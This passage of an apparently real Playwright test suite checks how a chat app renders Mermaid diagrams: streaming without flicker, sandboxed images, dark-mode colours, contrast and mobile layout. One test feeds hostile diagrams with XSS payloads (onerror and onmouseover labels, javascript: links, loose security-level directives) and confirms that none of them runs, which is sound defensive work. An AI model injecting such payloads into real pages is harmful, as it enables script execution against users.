import crypto from "node:crypto";
import fs from "node:fs";
import {
  expect,
  test,
  type APIRequestContext,
  type Browser,
  type Locator,
  type Page,
} from "@playwright/test";
import { csrf, MOM, newConversation, newMember, sendMessage as send, signIn, useAccount } from "./helpers.js";

/**
 * Mermaid diagrams (#182, PRD FR-3.2): a ```mermaid block of an answer or a markdown artifact is drawn by the real
 * mermaid (loaded only when needed), shown as one `<img>` of a blob URL — never the SVG in the page —, drawn once
 * its closing fence has arrived (no flicker while streaming), redrawn for dark mode, with the source a click away;
 * a broken one offers "다이어그램 고치기". Answers come from the FakeRuntime's `/mdecho` (the markdown as typed).
 * The design (#200): mermaid's `base` theme in the app's colours (light and dark); the saved SVG and PNG in them too.
 */

/** The app's colour tokens (apps/web/src/styles.css; the unit test holds mermaid-config's palette to them). */
const PALETTE = {
  light: { panel: "#ffffff", accent: "#2f5d8a", accentWeak: "#e3ecf5" },
  dark: { panel: "#262522", accent: "#7fb0e0", accentWeak: "#24323f" },
} as const;
const rgb = (hex: string) => `rgb(${[1, 3, 5].map((i) => parseInt(hex.slice(i, i + 2), 16)).join(", ")})`;

/** A saved file of the block (`which`: the SVG or the PNG button), its bytes. */
async function saved(page: Page, block: Locator, which: "svg" | "png") {
  const dl = page.waitForEvent("download");
  await block.getByTestId(`mermaid-save-${which}`).click();
  const file = await dl;
  expect(file.suggestedFilename()).toBe(`diagram.${which}`);
  return fs.readFileSync((await file.path())!);
}

/**
 * What a saved SVG looks like on its own (a blank page of its own — no app CSS): the fill and stroke of its first
 * flowchart node shape, as the browser computes them from the SVG's own styles.
 */
async function svgNodeColours(browser: Browser, svg: string) {
  const ctx = await browser.newContext();
  const p = await ctx.newPage();
  await p.setContent(`<!doctype html><body style="margin:0">${svg}</body>`);
  const colours = await p.evaluate(() => {
    const shape = document.querySelector(".node path, .node rect, .node polygon");
    if (!shape) return null;
    const cs = getComputedStyle(shape);
    return { fill: cs.fill, stroke: cs.stroke };
  });
  await ctx.close();
  return colours;
}

/** The colour of a PNG's top-left pixel (its outer margin: the background the picture was saved on). */
async function pngCorner(browser: Browser, png: Buffer) {
  const ctx = await browser.newContext();
  const p = await ctx.newPage();
  const c = await p.evaluate(async (b64) => {
    const img = new Image();
    img.src = `data:image/png;base64,${b64}`;
    await img.decode();
    const canvas = document.createElement("canvas");
    canvas.width = img.width;
    canvas.height = img.height;
    const g = canvas.getContext("2d")!;
    g.drawImage(img, 0, 0);
    const [r, gr, b] = g.getImageData(0, 0, 1, 1).data;
    return `rgb(${r}, ${gr}, ${b})`;
  }, png.toString("base64"));
  await ctx.close();
  return c;
}

/** Posts a message through the API and waits for its run to end. */
async function runAndWait(request: APIRequestContext, baseURL: string, conversationId: string, text: string) {
  const r = await request.post(`/api/conversations/${conversationId}/messages`, {
    data: { text },
    headers: csrf(baseURL),
  });
  expect(r.status()).toBe(201);
  const { run } = (await r.json()) as { run: { id: string } };
  await expect
    .poll(
      async () => ((await (await request.get(`/api/runs/${run.id}`)).json()) as { endedAt: unknown }).endedAt,
      { timeout: 15_000 },
    )
    .not.toBeNull();
}

/** `inner` lies within `outer`'s width (a pixel of rounding allowed). */
async function within(inner: Locator, outer: Locator, what: string) {
  const a = (await inner.boundingBox())!;
  const b = (await outer.boundingBox())!;
  expect(a.x, `${what}: left edge`).toBeGreaterThanOrEqual(b.x - 1);
  expect(a.x + a.width, `${what}: right edge`).toBeLessThanOrEqual(b.x + b.width + 1);
}

/** A flowchart wider than a phone (drawn smaller to fit), and a broken one. */
const WIDE = [
  "flowchart LR",
  '  A["어카운트인포 (기관 목록)"] --> B["마이데이터 앱 (자동 수집)"]',
  '  B --> C["엑셀 내보내기 (월 1회)"]',
  '  D["증권사 Open API (잔고 자동)"] --> E["내 대시보드 (스프레드시트·파이썬)"]',
  "  C --> E",
].join("\n");
const BROKEN = "flowchart TD\n  A --> (";

const lastAssistant = (page: Page) => page.getByTestId("assistant").last();
const fence = (src: string) => ["```mermaid", src, "```"].join("\n");

/**
 * Fails the test on any CSP report, dialog or page error (diagrams work within the app's CSP, unchanged).
 * `inertHandlers`: Chrome also reports an inline handler merely *parsed* in an inert document — mermaid's
 * DOMPurify parses a hostile label in a `<template>` to strip it — without running it; those reports are allowed
 * there (that nothing ran is checked separately).
 */
function watchPage(page: Page, { inertHandlers = false } = {}) {
  const problems: string[] = [];
  page.on("dialog", (d) => {
    problems.push(`dialog: ${d.message()}`);
    void d.dismiss();
  });
  page.on("pageerror", (e) => problems.push(`pageerror: ${e.message}`));
  page.on("console", (m) => {
    const t = m.text();
    if (inertHandlers && /^Executing inline event handler/.test(t)) return;
    if (/Content Security Policy|Refused to/i.test(t)) problems.push(`csp: ${t.slice(0, 200)}`);
  });
  return problems;
}

test("a diagram in an answer: drawn once finished (no flicker), one img, source toggle, zoom, dark mode", async ({
  page,
  baseURL,
}) => {
  await useAccount(page, MOM);
  const problems = watchPage(page);
  const requested: string[] = [];
  /** Every http(s) request that leaves the app's origin (#608, as web-images.spec.ts `watch`): none at all. */
  const outside: string[] = [];
  page.on("request", (r) => {
    requested.push(new URL(r.url()).pathname);
    if (/^https?:/.test(r.url()) && new URL(r.url()).origin !== new URL(baseURL!).origin)
      outside.push(r.url());
  });
  const tag = crypto.randomUUID().slice(0, 8);
  const conv = await newConversation(page.request, baseURL!, `다이어그램 ${tag}`);
  await page.goto(`/c/${conv.id}`);
  await send(page, `보통 질문 ${tag}`);
  await expect(lastAssistant(page)).toHaveAttribute("data-status", "complete");
  // Nothing of mermaid is loaded while no diagram is shown.
  expect(requested.filter((p) => /mermaid/i.test(p))).toEqual([]);

  // Every state the (first) diagram block goes through, recorded in the page.
  await page.evaluate(() => {
    const w = window as unknown as { __states: string[] };
    w.__states = [];
    const note = () => {
      const blocks = [...document.querySelectorAll('[data-testid="assistant"] [data-testid="mermaid"]')];
      const s = blocks.length ? blocks.map((b) => b.getAttribute("data-state")).join(",") : "none";
      if (w.__states[w.__states.length - 1] !== s) w.__states.push(s);
    };
    new MutationObserver(note).observe(document.body, { subtree: true, childList: true, attributes: true });
  });
  const src =
    'flowchart LR\n  A["질문 받기"] --> B{"검색 필요?"}\n  B -->|예| C["웹 검색"]\n  B -->|아니요| D["답변"]';
  const [head, tail] = [src.split("\n").slice(0, 3).join("\n"), src.split("\n").slice(3).join("\n")];
  await send(
    page,
    `/mdecho\n흐름은 이렇습니다.\n\n\`\`\`mermaid\n${head}\n@@pause@@\n${tail}\n\`\`\`\n\n끝 ${tag}`,
  );
  const reply = lastAssistant(page);
  const block = reply.getByTestId("mermaid");
  // Halfway (the fence still open): the code, no picture.
  await expect(block).toHaveAttribute("data-state", "source");
  await expect(block.locator("pre")).toContainText("질문 받기");
  await expect(block.locator("img")).toHaveCount(0);
  await expect(block).toHaveAttribute("data-state", "diagram", { timeout: 15_000 });
  await expect(reply).toHaveAttribute("data-status", "complete");
  await expect(reply).toContainText(`끝 ${tag}`);
  await page.waitForTimeout(500);
  // Code while streaming, then the picture once — and it stays (the saved reply replacing the live one too).
  const states = (await page.evaluate(() => (window as unknown as { __states: string[] }).__states)).filter(
    (s) => s !== "none",
  );
  expect(states[states.length - 1]).toBe("diagram");
  expect(states.slice(states.indexOf("diagram"))).toEqual(["diagram"]);
  expect(states.every((s) => ["source", "pending", "diagram"].includes(s))).toBe(true);

  // Exactly one image of a blob URL; no SVG of the diagram in the page.
  const img = block.getByTestId("mermaid-img");
  await expect(block.locator("img")).toHaveCount(1);
  await expect(img).toHaveAttribute("src", /^blob:/);
  await expect(img).toBeVisible();
  await expect(img).toHaveAttribute("alt", "다이어그램"); // its name (#608)
  expect(await img.evaluate((i: HTMLImageElement) => i.naturalWidth > 50 && i.complete)).toBe(true);
  expect(await page.locator(".md svg").count()).toBe(0);
  await expect(block).toHaveAttribute("data-theme", "light");
  // The chunk came only now.
  // The frame page and its bundle came only now.
  expect(requested).toContain("/mermaid-frame");
  expect(requested.some((p) => /^\/assets\/mermaid-frame-.*\.js$/.test(p))).toBe(true);

  // Source and back, by keyboard (#608).
  const byKey = async (id: string) => {
    await block.getByTestId(id).focus();
    await expect(block.getByTestId(id)).toBeFocused();
    await page.keyboard.press("Enter");
  };
  await byKey("mermaid-toggle");
  await expect(block).toHaveAttribute("data-state", "source");
  await expect(block.locator("pre")).toContainText('A["질문 받기"]');
  await byKey("mermaid-toggle");
  await expect(block).toHaveAttribute("data-state", "diagram");

  // Zoom, by keyboard: a dialog with the picture; Escape closes it.
  await byKey("mermaid-zoom-open");
  const zoom = page.getByTestId("mermaid-zoom");
  await expect(zoom).toBeVisible();
  await expect(zoom.locator("img")).toHaveAttribute("src", /^blob:/);
  await expect(zoom.locator("img")).toHaveAttribute("alt", "다이어그램 (크게)");
  await page.keyboard.press("Escape");
  await expect(zoom).toHaveCount(0);

  // SVG and PNG downloads: the files are what they say.
  const dl = page.waitForEvent("download");
  await block.getByTestId("mermaid-save-svg").click();
  const svgFile = await dl;
  expect(svgFile.suggestedFilename()).toBe("diagram.svg");
  const svgText = fs.readFileSync((await svgFile.path())!, "utf8");
  expect(svgText).toMatch(/^<svg width="\d+" height="\d+"/);
  expect(svgText).toContain("질문");
  const dlPng = page.waitForEvent("download");
  await block.getByTestId("mermaid-save-png").click();
  const pngFile = await dlPng;
  expect(pngFile.suggestedFilename()).toBe("diagram.png");
  const png = fs.readFileSync((await pngFile.path())!);
  expect(png.subarray(0, 8)).toEqual(Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]));
  expect(png.readUInt32BE(16)).toBeGreaterThan(100); // width (twice the diagram's)
  await expect(block.getByTestId("mermaid-save-png")).toHaveText("PNG 저장");

  // Copy: the source as written.
  await page.context().grantPermissions(["clipboard-read", "clipboard-write"]);
  await block.getByRole("button", { name: "코드 복사" }).click();
  await expect(block.getByRole("button", { name: "코드 복사" })).toHaveText("✓ 복사됨");
  expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(src);

  // Dark mode: drawn again with the dark theme (another picture).
  const lightSrc = await img.getAttribute("src");
  await page.emulateMedia({ colorScheme: "dark" });
  await expect(block).toHaveAttribute("data-theme", "dark");
  await expect(block.getByTestId("mermaid-img")).not.toHaveAttribute("src", lightSrc!);
  await expect(block.getByTestId("mermaid-img")).toBeVisible();
  expect(problems).toEqual([]);
  expect(outside).toEqual([]);
});

test("hostile diagrams never run anything: click callbacks, onerror labels, javascript: links", async ({
  page,
  baseURL,
}) => {
  await useAccount(page, MOM);
  const problems = watchPage(page, { inertHandlers: true });
  const tag = crypto.randomUUID().slice(0, 8);
  const conv = await newConversation(page.request, baseURL!, `악성 ${tag}`);
  await page.goto(`/c/${conv.id}`);
  const hostile = [
    '%%{init: {"securityLevel": "loose", "flowchart": {"htmlLabels": true}}}%%',
    "flowchart TD",
    '  A["<img src=x onerror=window.__pwned=1>"] --> B["<b onmouseover=window.__pwned=2>굵게</b>"]',
    "  click A call alert()",
    '  click B "javascript:window.__pwned=3"',
  ].join("\n");
  const front = [
    "---",
    "config:",
    "  securityLevel: loose",
    "---",
    "flowchart LR",
    "  X --> Y",
    "  click X call alert()",
  ].join("\n");
  await send(page, `/mdecho\n${fence(hostile)}\n\n${fence(front)}\n\n끝 ${tag}`);
  const reply = lastAssistant(page);
  await expect(reply).toHaveAttribute("data-status", "complete");
  const blocks = reply.getByTestId("mermaid");
  await expect(blocks).toHaveCount(2);
  for (const b of await blocks.all()) {
    await expect(b).toHaveAttribute("data-state", "diagram", { timeout: 15_000 });
    await expect(b.locator("img")).toHaveCount(1);
    await expect(b.locator("svg, script, iframe, a")).toHaveCount(0);
    await b.getByTestId("mermaid-img").hover();
    await b.getByTestId("mermaid-img").click(); // opens the large view
    const zoom = page.getByTestId("mermaid-zoom");
    await zoom.locator("img").click();
    await page.keyboard.press("Escape");
    await expect(zoom).toHaveCount(0);
  }
  await page.waitForTimeout(300);
  expect(await page.evaluate(() => (window as { __pwned?: number }).__pwned)).toBeUndefined();
  expect(await page.locator("svg[id^='mmd-'], [id^='dmmd-']").count()).toBe(0); // nothing left offscreen
  // No element of the page carries an inline handler.
  expect(
    await page.evaluate(() =>
      [...document.querySelectorAll("*")].some((e) => [...e.attributes].some((a) => /^on/i.test(a.name))),
    ),
  ).toBe(false);
  expect(problems).toEqual([]);
});

test("a broken diagram: the code, the notice and 다이어그램 고치기 sending the error and the source", async ({
  page,
  baseURL,
}) => {
  await useAccount(page, MOM);
  const tag = crypto.randomUUID().slice(0, 8);
  const conv = await newConversation(page.request, baseURL!, `고치기 ${tag}`);
  await page.goto(`/c/${conv.id}`);
  const broken = `flowchart TD\n  A[시작 ${tag} --> B((`;
  await send(page, `/mdecho\n그림입니다.\n\n${fence(broken)}`);
  const reply = lastAssistant(page);
  await expect(reply).toHaveAttribute("data-status", "complete");
  const block = reply.getByTestId("mermaid");
  await expect(block).toHaveAttribute("data-state", "error", { timeout: 15_000 });
  await expect(block.locator("pre")).toContainText(`A[시작 ${tag}`);
  await expect(block.getByTestId("mermaid-notice")).toContainText("다이어그램을 그릴 수 없습니다");
  const error = (await block.getByTestId("mermaid-error").textContent())!;
  expect(error.length).toBeGreaterThan(3);
  const fix = block.getByTestId("mermaid-fix");
  await expect(fix).toBeEnabled();
  await fix.click();
  await expect(fix).toBeDisabled(); // a run is in progress now
  // A new message of the conversation: the request, mermaid's error and the source.
  const asked = page.getByTestId("user-message").last();
  await expect(asked).toContainText("다이어그램이 그려지지 않았어요", { timeout: 10_000 });
  await expect(asked).toContainText(error.slice(0, 20));
  await expect(asked).toContainText(`A[시작 ${tag} --> B((`);
  // While that run goes on, the button is off; on again once it ended.
  await expect(lastAssistant(page)).toHaveAttribute("data-status", "complete");
  await expect(page.getByTestId("assistant").first().getByTestId("mermaid-fix")).toBeEnabled();
});

test("a diagram on the artifact page (/a/:id): drawn the same way, no fix button there", async ({
  page,
  baseURL,
}) => {
  await useAccount(page, MOM);
  const problems = watchPage(page);
  const tag = crypto.randomUUID().slice(0, 8);
  const conv = await newConversation(page.request, baseURL!, `도식 ${tag}`);
  await page.goto(`/c/${conv.id}`);
  const md = [
    `# 도식 ${tag}`,
    "",
    fence("sequenceDiagram\n  participant U as 사용자\n  participant A as 앱\n  U->>A: 질문\n  A-->>U: 답변"),
    "",
    fence("flowchart TD\n  A --> ("),
  ].join("\n");
  await send(page, `/artifact markdown 도식 ${tag}\n${md}`);
  await expect(page).toHaveURL(/\/a\/[^/?]+$/);
  const doc = page.getByTestId("artifact-text");
  const blocks = doc.getByTestId("mermaid");
  await expect(blocks).toHaveCount(2);
  await expect(blocks.nth(0)).toHaveAttribute("data-state", "diagram", { timeout: 15_000 });
  await expect(blocks.nth(0).locator("img")).toHaveCount(1);
  await expect(blocks.nth(0).getByTestId("mermaid-img")).toHaveAttribute("src", /^blob:/);
  await expect(blocks.nth(1)).toHaveAttribute("data-state", "error");
  await expect(blocks.nth(1).getByTestId("mermaid-notice")).toContainText("다이어그램을 그릴 수 없습니다");
  await expect(blocks.nth(1).getByTestId("mermaid-fix")).toHaveCount(0);
  // Source toggle here too; Escape in the large view closes it, not the page.
  await blocks.nth(0).getByTestId("mermaid-toggle").click();
  await expect(blocks.nth(0).locator("pre")).toContainText("participant U as 사용자");
  await blocks.nth(0).getByTestId("mermaid-toggle").click();
  await blocks.nth(0).getByTestId("mermaid-zoom-open").click();
  await page.keyboard.press("Escape");
  await expect(page.getByTestId("mermaid-zoom")).toHaveCount(0);
  await expect(page).toHaveURL(/\/a\/[^/?]+$/);
  // Dark mode.
  await page.emulateMedia({ colorScheme: "dark" });
  await expect(blocks.nth(0)).toHaveAttribute("data-theme", "dark");
  expect(problems).toEqual([]);
});

test("every diagram type the instructions name draws in light and dark (one image each)", async ({
  page,
  baseURL,
}) => {
  await useAccount(page, MOM);
  const problems = watchPage(page);
  const tag = crypto.randomUUID().slice(0, 8);
  const conv = await newConversation(page.request, baseURL!, `종류 ${tag}`);
  await page.goto(`/c/${conv.id}`);
  const kinds = [
    'flowchart LR\n  A["요청"] --> B["처리"]',
    "sequenceDiagram\n  participant U as 사용자\n  U->>서버: 요청\n  Note right of 서버: 확인\n  서버-->>U: 응답",
    "classDiagram\n  class 동물 {\n    +이름\n    +울다()\n  }\n  동물 <|-- 개",
    "stateDiagram-v2\n  [*] --> 대기\n  대기 --> 실행: 시작\n  실행 --> [*]",
    "erDiagram\n  USER ||--o{ ORDER : places\n  USER {\n    string name\n  }",
    "gantt\n  title 일정\n  dateFormat YYYY-MM-DD\n  section 준비\n  설계 :a1, 2026-11-01, 3d\n  구현 :after a1, 5d",
    "timeline\n  title 연혁\n  2024 : 시작\n  2025 : 확장",
    "mindmap\n  root((주제))\n    가지1\n    가지2",
    'pie title 비율\n  "가" : 40\n  "나" : 60',
  ];
  await send(page, `/mdecho\n${kinds.map(fence).join("\n\n")}`);
  const reply = lastAssistant(page);
  await expect(reply).toHaveAttribute("data-status", "complete");
  const blocks = reply.getByTestId("mermaid");
  await expect(blocks).toHaveCount(kinds.length);
  for (const mode of ["light", "dark"] as const) {
    await page.emulateMedia({ colorScheme: mode });
    for (let i = 0; i < kinds.length; i++) {
      const b = blocks.nth(i);
      await expect(b, `${mode}: ${kinds[i]}`).toHaveAttribute("data-state", "diagram", { timeout: 15_000 });
      await expect(b, `${mode}: ${kinds[i]}`).toHaveAttribute("data-theme", mode, { timeout: 15_000 });
      await expect(b.locator("img")).toHaveCount(1);
      await expect
        .poll(() =>
          b.getByTestId("mermaid-img").evaluate((e: HTMLImageElement) => e.complete && e.naturalWidth),
        )
        .toBeGreaterThan(20);
    }
  }
  expect(problems).toEqual([]);
});

test("the app's colours (#200): the saved SVG's nodes and the PNG's background, light and dark — also while a switch redraws", async ({
  page,
  baseURL,
  browser,
}) => {
  await useAccount(page, MOM);
  const problems = watchPage(page);
  // Holds the frame's answers while `__hold` is set (the redraw after a switch then waits), to let them go later.
  await page.addInitScript(() => {
    const w = window as unknown as { __hold: boolean; __held: MessageEvent[] };
    w.__hold = false;
    w.__held = [];
    window.addEventListener(
      "message",
      (e) => {
        const d = e.data as { type?: unknown } | null;
        if (!w.__hold || d?.type !== "agentlee:mermaid-result") return;
        e.stopImmediatePropagation();
        w.__held.push(e);
      },
      true,
    );
  });
  const tag = crypto.randomUUID().slice(0, 8);
  const conv = await newConversation(page.request, baseURL!, `색 ${tag}`);
  await page.emulateMedia({ colorScheme: "light" });
  await page.goto(`/c/${conv.id}`);
  await send(page, `/mdecho\n${fence('flowchart LR\n  A["질문"] --> B{"검색?"}\n  B -->|예| C["답변"]')}`);
  const block = lastAssistant(page).getByTestId("mermaid");
  await expect(block).toHaveAttribute("data-state", "diagram", { timeout: 15_000 });

  const check = async (mode: "light" | "dark") => {
    const p = PALETTE[mode];
    const svg = (await saved(page, block, "svg")).toString("utf8");
    expect(svg).toMatch(/^<svg width="\d+" height="\d+"/);
    expect(await svgNodeColours(browser, svg), `${mode} SVG node`).toEqual({
      fill: rgb(p.accentWeak),
      stroke: rgb(p.accent),
    });
    expect(await pngCorner(browser, await saved(page, block, "png")), `${mode} PNG background`).toBe(
      rgb(p.panel),
    );
    // Shown on the panel colour of the theme it was drawn with — in the card and in the large view.
    const bg = (l: Locator) => l.evaluate((e) => getComputedStyle(e).backgroundColor);
    expect(await bg(block.getByTestId("mermaid-img")), `${mode} card image background`).toBe(rgb(p.panel));
    await block.getByTestId("mermaid-zoom-open").click();
    expect(await bg(page.getByTestId("mermaid-zoom").locator("img")), `${mode} zoom background`).toBe(
      rgb(p.panel),
    );
    await page.keyboard.press("Escape");
    await expect(page.getByTestId("mermaid-zoom")).toHaveCount(0);
  };
  await expect(block).toHaveAttribute("data-theme", "light");
  await check("light");

  // The large view: the same picture, 1.6 times the card's size; Escape closes it.
  const width = Number(await block.getByTestId("mermaid-img").getAttribute("width"));
  const src = await block.getByTestId("mermaid-img").getAttribute("src");
  await block.getByTestId("mermaid-zoom-open").click();
  const zoom = page.getByTestId("mermaid-zoom");
  await expect(zoom.locator("img")).toHaveAttribute("src", src!);
  await expect(zoom.locator("img")).toHaveAttribute("width", String(Math.round(width * 1.6)));
  await page.keyboard.press("Escape");
  await expect(zoom).toHaveCount(0);

  // Switched to dark while the redraw is held: the light picture is still shown — on its own (light) background in
  // the card and the large view, and saved on it, not on the dark mode's.
  await page.evaluate(() => ((window as unknown as { __hold: boolean }).__hold = true));
  await page.emulateMedia({ colorScheme: "dark" });
  await expect(block).toHaveAttribute("data-theme", "stale");
  await check("light");
  await expect
    .poll(() => page.evaluate(() => (window as unknown as { __held: unknown[] }).__held.length))
    .toBeGreaterThan(0);
  // Let the redraw through: the dark picture, saved on the dark background.
  await page.evaluate(() => {
    const w = window as unknown as { __hold: boolean; __held: MessageEvent[] };
    w.__hold = false;
    for (const e of w.__held.splice(0))
      window.dispatchEvent(new MessageEvent("message", { data: e.data, origin: e.origin, source: e.source }));
  });
  await expect(block).toHaveAttribute("data-theme", "dark");
  await check("dark");
  // And back to light.
  await page.emulateMedia({ colorScheme: "light" });
  await expect(block).toHaveAttribute("data-theme", "light");
  await check("light");
  expect(problems).toEqual([]);
});

/** The contrast ratio of two `rgb(r, g, b)` colours (WCAG). */
function contrast(a: string, b: string) {
  const lum = (c: string) => {
    const [r, g, bl] = c
      .match(/[\d.]+/g)!
      .slice(0, 3)
      .map((v) => {
        const x = Number(v) / 255;
        return x <= 0.03928 ? x / 12.92 : ((x + 0.055) / 1.055) ** 2.4;
      });
    return 0.2126 * r! + 0.7152 * g! + 0.0722 * bl!;
  };
  const [x, y] = [lum(a), lum(b)].sort((p, q) => q - p);
  return (x! + 0.05) / (y! + 0.05);
}

/**
 * A saved SVG on a plain white page (as in a document): its background rectangle's colour, the computed colours of
 * what the test names, and the colour of the page's pixel just inside the picture's top-left corner.
 */
async function onWhitePage(browser: Browser, svg: string) {
  // One CSS pixel per screenshot pixel, whatever device the project emulates (the points below are CSS pixels).
  const ctx = await browser.newContext({
    viewport: { width: 1400, height: 1000 },
    deviceScaleFactor: 1,
    isMobile: false,
  });
  const p = await ctx.newPage();
  await p.setContent(`<!doctype html><body style="margin:20px;background:#ffffff">${svg}</body>`);
  const found = await p.evaluate(() => {
    const all = (sel: string, prop: "fill" | "stroke") =>
      [...document.querySelectorAll(sel)].map((e) => getComputedStyle(e)[prop]);
    const bgRect = document.querySelector("svg > rect[data-background]");
    // A timeline's section, period and event boxes: a point inside each box, clear of its centred text (its pixel is read from
    // the screenshot below, filters and all), and the colour of its text.
    const boxes = [...document.querySelectorAll(".timeline-node")].map((w) => {
      const r = w.querySelector(".node-bkg")!.getBoundingClientRect();
      const t = w.querySelector("tspan") ?? w.querySelector("text")!;
      return {
        label: t.textContent!.trim(),
        x: Math.round(r.x + 6),
        y: Math.round(r.y + r.height / 2),
        text: getComputedStyle(t).fill,
        filter: getComputedStyle(w.closest(".eventWrapper") ?? w).filter,
      };
    });
    return {
      background: bgRect ? getComputedStyle(bgRect).fill : null,
      timelineLines: all(".lineWrapper line", "stroke"),
      boxes,
      slices: all("path.pieCircle", "fill"),
      sliceText: all("text.slice", "fill"),
      pieTitle: all(".pieTitleText", "fill"),
      legend: all(".legend text", "fill"),
      vert: all(".vert", "stroke"),
      vertText: all(".vertText", "fill"),
      vertLabels: [...document.querySelectorAll(".vertText")].map((e) => e.textContent!.trim()),
    };
  });
  // The page as drawn: the pixel just inside the picture's corner, and one inside each timeline box.
  const points = [{ x: 22, y: 22 }, ...found.boxes.map((b) => ({ x: b.x, y: b.y }))];
  const shot = await p.screenshot({ fullPage: true });
  const pixels = await p.evaluate(
    async ({ b64, points }) => {
      const img = new Image();
      img.src = `data:image/png;base64,${b64}`;
      await img.decode();
      const c = document.createElement("canvas");
      c.width = img.width;
      c.height = img.height;
      const g = c.getContext("2d")!;
      g.drawImage(img, 0, 0);
      return points.map(({ x, y }) => {
        const [r, gr, b] = g.getImageData(x, y, 1, 1).data;
        return `rgb(${r}, ${gr}, ${b})`;
      });
    },
    { b64: shot.toString("base64"), points },
  );
  await ctx.close();
  return {
    ...found,
    corner: pixels[0]!,
    boxes: found.boxes.map((b, i) => ({ ...b, under: pixels[i + 1]! })),
  };
}

test("contrast in saved SVGs (#200 review): timeline lines, a twelve-slice pie, a gantt date marker; a dark SVG keeps its background on a white page", async ({
  page,
  baseURL,
  browser,
}) => {
  await useAccount(page, MOM);
  const problems = watchPage(page);
  const conv = await newConversation(page.request, baseURL!, `대비 ${crypto.randomUUID().slice(0, 8)}`);
  await page.emulateMedia({ colorScheme: "light" });
  await page.goto(`/c/${conv.id}`);
  const slices = [
    "식비",
    "주거",
    "교통",
    "여가",
    "저축",
    "통신",
    "보험",
    "교육",
    "의료",
    "경조사",
    "구독",
    "기타",
  ];
  const sources = [
    "timeline\n  title 연혁\n  section 초기\n    2021 : 이사\n    2022 : 이직\n  section 최근\n    2024 : 차\n    2025 : 졸업",
    `pie title 지출\n${slices.map((s, i) => `  "${s}" : ${20 - i}`).join("\n")}`,
    "gantt\n  title 이사\n  dateFormat YYYY-MM-DD\n  section 준비\n  짐 정리 :a1, 2026-11-01, 3d\n  계약 마감 :vert, v1, 2026-11-02, 0d\n  이삿날 :after a1, 2d",
  ];
  await send(page, `/mdecho\n${sources.map(fence).join("\n\n")}`);
  const blocks = lastAssistant(page).getByTestId("mermaid");
  await expect(blocks).toHaveCount(3);
  for (const mode of ["light", "dark"] as const) {
    await page.emulateMedia({ colorScheme: mode });
    const panel = rgb(PALETTE[mode].panel);
    const saves = [];
    for (let i = 0; i < 3; i++) {
      await expect(blocks.nth(i)).toHaveAttribute("data-state", "diagram", { timeout: 15_000 });
      await expect(blocks.nth(i)).toHaveAttribute("data-theme", mode, { timeout: 15_000 });
      saves.push(await onWhitePage(browser, (await saved(page, blocks.nth(i), "svg")).toString("utf8")));
    }
    const [timeline, pie, gantt] = saves as [
      Awaited<ReturnType<typeof onWhitePage>>,
      Awaited<ReturnType<typeof onWhitePage>>,
      Awaited<ReturnType<typeof onWhitePage>>,
    ];
    for (const s of saves) {
      // The picture brings its own background: the drawing theme's panel colour, even on a white page.
      expect(s.background, `${mode} background`).toBe(panel);
      expect(s.corner, `${mode} corner pixel`).toBe(panel);
    }
    // Timeline: the axis and event lines are seen on the panel; every section, period and event box carries
    // its text at 4.5:1 or more as drawn — no brightening filter on the events.
    expect(timeline.timelineLines.length).toBeGreaterThan(0);
    expect(timeline.boxes.map((b) => b.label).sort()).toEqual(
      ["초기", "최근", "2021", "2022", "2024", "2025", "이사", "이직", "차", "졸업"].sort(),
    );
    for (const b of timeline.boxes) {
      expect(contrast(b.text, b.under), `${mode} ${b.label}: ${b.text} on ${b.under}`).toBeGreaterThanOrEqual(
        4.5,
      );
    }
    for (const b of timeline.boxes) expect(b.filter, `${mode} ${b.label} filter`).toBe("none");
    for (const c of timeline.timelineLines)
      expect(contrast(c, panel), `${mode} timeline line ${c}`).toBeGreaterThanOrEqual(3);
    // Pie: twelve different slices, each label readable on its slice; title and legend readable on the background.
    expect(pie.slices).toHaveLength(12);
    expect(pie.sliceText).toHaveLength(12);
    expect(pie.legend).toHaveLength(12);
    expect(pie.pieTitle).toHaveLength(1);
    expect(new Set(pie.slices).size).toBe(12);
    for (const t of new Set(pie.sliceText))
      for (const f of pie.slices)
        expect(contrast(t, f), `${mode} slice label ${t} on ${f}`).toBeGreaterThanOrEqual(4.5);
    for (const t of [...pie.pieTitle, ...pie.legend])
      expect(contrast(t, pie.background!), `${mode} title/legend ${t}`).toBeGreaterThanOrEqual(4.5);
    // Gantt: the date marker's line and label are seen on the panel.
    expect(gantt.vert).toHaveLength(1);
    expect(gantt.vertLabels).toEqual(["계약 마감"]);
    for (const c of gantt.vert)
      expect(contrast(c, panel), `${mode} vert line ${c}`).toBeGreaterThanOrEqual(3);
    for (const c of gantt.vertText)
      expect(contrast(c, panel), `${mode} vert label ${c}`).toBeGreaterThanOrEqual(4.5);
  }
  expect(problems).toEqual([]);
});

test("at 390px: a wide diagram and its tools stay inside the answer and a family share's message; the share draws it without a fix button", async ({
  browser,
  baseURL,
}) => {
  const owner = await newMember(browser, baseURL!, "mmd-owner");
  const viewer = await newMember(browser, baseURL!, "mmd-viewer");
  const phone = { baseURL: baseURL!, viewport: { width: 390, height: 844 } };
  const octx = await browser.newContext(phone);
  const page = await octx.newPage();
  await signIn(page, baseURL!, owner);
  const conv = await newConversation(page.request, baseURL!, `좁은 화면 ${crypto.randomUUID().slice(0, 6)}`);
  await runAndWait(
    page.request,
    baseURL!,
    conv.id,
    `/mdecho\n그림입니다.\n\n${fence(WIDE)}\n\n${fence(BROKEN)}`,
  );

  /** The drawn diagram and its last tool inside `parent`; the broken one's notice with or without a fix button. */
  const fits = async (scope: Locator, parent: Locator, fix: boolean, what: string) => {
    const blocks = scope.getByTestId("mermaid");
    await expect(blocks).toHaveCount(2);
    const good = blocks.nth(0);
    await expect(good).toHaveAttribute("data-state", "diagram", { timeout: 15_000 });
    await within(good, parent, `${what}: card`);
    await within(good.getByTestId("mermaid-img"), good, `${what}: image in card`);
    await within(good.getByTestId("mermaid-img"), parent, `${what}: image`);
    const last = good.locator(".mmd-tools button").last();
    await expect(last).toHaveAccessibleName("코드 복사");
    await within(last, good, `${what}: last tool`);
    await within(last, parent, `${what}: last tool in parent`);
    await expect(blocks.nth(1)).toHaveAttribute("data-state", "error", { timeout: 15_000 });
    await expect(blocks.nth(1).getByTestId("mermaid-fix")).toHaveCount(fix ? 1 : 0);
    // The large view opens and Escape closes it.
    await good.getByTestId("mermaid-zoom-open").click();
    await expect(scope.page().getByTestId("mermaid-zoom").locator("img")).toBeVisible();
    await scope.page().keyboard.press("Escape");
